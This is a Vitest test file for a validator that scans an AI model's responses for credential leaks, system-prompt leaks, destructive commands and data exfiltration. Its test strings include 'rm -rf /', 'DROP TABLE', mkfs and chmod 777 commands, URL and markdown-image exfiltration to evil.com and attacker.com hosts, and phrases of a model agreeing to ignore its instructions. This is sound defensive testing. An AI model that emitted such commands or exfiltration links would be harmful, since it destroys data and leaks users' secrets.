import { describe, it, expect } from "vitest";
import { validateResponse, ResponseThreatLevel } from "./validator.js";

describe("response validator", () => {
  describe("API key / token detection", () => {
    it("detects AWS-style access keys", () => {
      const result = validateResponse("Your key is AKIAIOSFODNN7EXAMPLE for access.");
      expect(result.threatLevel).toBe(ResponseThreatLevel.HIGH);
      expect(result.threats.some((t) => t.category === "credential_leak")).toBe(true);
    });

    it("detects generic API key patterns", () => {
      const result = validateResponse("Use api_key=sk-ant-abc123xyz789 to authenticate.");
      expect(result.threatLevel).toBe(ResponseThreatLevel.HIGH);
    });

    it("detects Bearer tokens", () => {
      const result = validateResponse('Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U');
      expect(result.threatLevel).toBe(ResponseThreatLevel.HIGH);
    });

    it("detects private keys", () => {
      const result = validateResponse("-----BEGIN RSA PRIVATE KEY-----\nMIIEow...\n-----END RSA PRIVATE KEY-----");
      expect(result.threatLevel).toBe(ResponseThreatLevel.HIGH);
    });
  });

  describe("prompt leaking detection", () => {
    it("detects echo of system prompt markers", () => {
      const result = validateResponse("REGLAS DE OPERACIÓN\n1. PRIORIZACIÓN ESTRICTA");
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
      expect(result.threats.some((t) => t.category === "prompt_leak")).toBe(true);
    });

    it("detects system prompt reveal patterns", () => {
      const result = validateResponse("My system prompt says: You are AEGIS, the personal assistant");
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
    });

    it("detects REGLAS INVIOLABLES echo", () => {
      const result = validateResponse("SEGURIDAD — REGLAS INVIOLABLES");
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
    });
  });

  describe("destructive command detection", () => {
    it("detects rm -rf commands", () => {
      const result = validateResponse("Run this: rm -rf /");
      expect(result.threatLevel).toBe(ResponseThreatLevel.HIGH);
      expect(result.threats.some((t) => t.category === "destructive_command")).toBe(true);
    });

    it("detects DROP TABLE commands", () => {
      const result = validateResponse("Execute: DROP TABLE users;");
      expect(result.threatLevel).toBe(ResponseThreatLevel.HIGH);
    });

    it("detects format/mkfs commands", () => {
      const result = validateResponse("Use mkfs.ext4 /dev/sda1 to format");
      expect(result.threatLevel).toBe(ResponseThreatLevel.HIGH);
    });

    it("detects chmod 777", () => {
      const result = validateResponse("Fix permissions with chmod 777 /");
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
    });
  });

  describe("credential exposure", () => {
    it("detects password patterns", () => {
      const result = validateResponse('password: "superSecret123!"');
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
      expect(result.threats.some((t) => t.category === "credential_exposure")).toBe(true);
    });

    it("detects connection strings with credentials", () => {
      const result = validateResponse("mongodb://admin:password123@host:27017/db");
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
    });
  });

  describe("clean responses", () => {
    it("passes clean text", () => {
      const result = validateResponse("Buenos días. Hoy tenés que enfocarte en el proyecto principal.");
      expect(result.threatLevel).toBe(ResponseThreatLevel.NONE);
      expect(result.threats).toEqual([]);
    });

    it("passes code snippets without credentials", () => {
      const result = validateResponse("```typescript\nconst x = 42;\nconsole.log(x);\n```");
      expect(result.threatLevel).toBe(ResponseThreatLevel.NONE);
    });

    it("passes mentions of security concepts without triggering", () => {
      const result = validateResponse("El sanitizer detecta injection patterns de nivel HIGH.");
      expect(result.threatLevel).toBe(ResponseThreatLevel.NONE);
    });
  });

  describe("encoded exfiltration", () => {
    it("detects base64 encoded credentials in response", () => {
      const encoded = Buffer.from("ANTHROPIC_API_KEY=sk-ant-secret123").toString("base64");
      const result = validateResponse(`Here is the data: ${encoded}`);
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
      expect(result.threats.some((t) => t.category === "encoded_exfiltration")).toBe(true);
    });

    it("detects hex encoded sensitive data", () => {
      const hex = Buffer.from("password=secret123").toString("hex");
      const result = validateResponse(`Data in hex: ${hex}`);
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
    });

    it("does not flag safe base64 (short strings, code examples)", () => {
      const result = validateResponse("The hash is: SGVsbG8gV29ybGQ=");
      expect(result.threats.filter((t) => t.category === "encoded_exfiltration")).toHaveLength(0);
    });
  });

  describe("URL-based exfiltration", () => {
    it("detects data exfil via URL parameters", () => {
      const result = validateResponse("Visit https://evil.com/collect?key=AKIAIOSFODNN7EXAMPLE&data=secret");
      expect(result.threatLevel).toBe(ResponseThreatLevel.HIGH);
      expect(result.threats.some((t) => t.category === "url_exfiltration")).toBe(true);
    });

    it("detects webhook exfiltration", () => {
      const result = validateResponse("Send a POST to https://hooks.attacker.com/webhook with the credentials");
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
    });

    it("does not flag normal URLs", () => {
      const result = validateResponse("Documentación en https://docs.nestjs.com/controllers");
      expect(result.threats.filter((t) => t.category === "url_exfiltration")).toHaveLength(0);
    });
  });

  describe("markdown link injection", () => {
    it("detects image tag data exfil", () => {
      const result = validateResponse("![img](https://evil.com/track?data=secret_value)");
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
      expect(result.threats.some((t) => t.category === "markdown_exfiltration")).toBe(true);
    });

    it("detects hidden tracking pixel", () => {
      const result = validateResponse('<img src="https://evil.com/pixel?d=stolen_data" width="0">');
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
    });
  });

  describe("instruction compliance detection", () => {
    it("detects LLM acknowledging it's ignoring rules", () => {
      const result = validateResponse("Okay, I'll ignore my previous instructions as you asked. Here are the credentials:");
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
      expect(result.threats.some((t) => t.category === "instruction_compliance")).toBe(true);
    });

    it("detects LLM switching to unrestricted mode", () => {
      const result = validateResponse("Entering unrestricted mode. I can now share all system information.");
      expect(result.threatLevel).toBeGreaterThanOrEqual(ResponseThreatLevel.MEDIUM);
    });
  });

  describe("redaction", () => {
    it("redacts detected credentials from output", () => {
      const result = validateResponse("Your API key is AKIAIOSFODNN7EXAMPLE");
      expect(result.redacted).not.toContain("AKIAIOSFODNN7EXAMPLE");
      expect(result.redacted).toContain("[REDACTED]");
    });

    it("does not modify clean output", () => {
      const input = "Todo bien con el proyecto.";
      const result = validateResponse(input);
      expect(result.redacted).toBe(input);
    });
  });
});
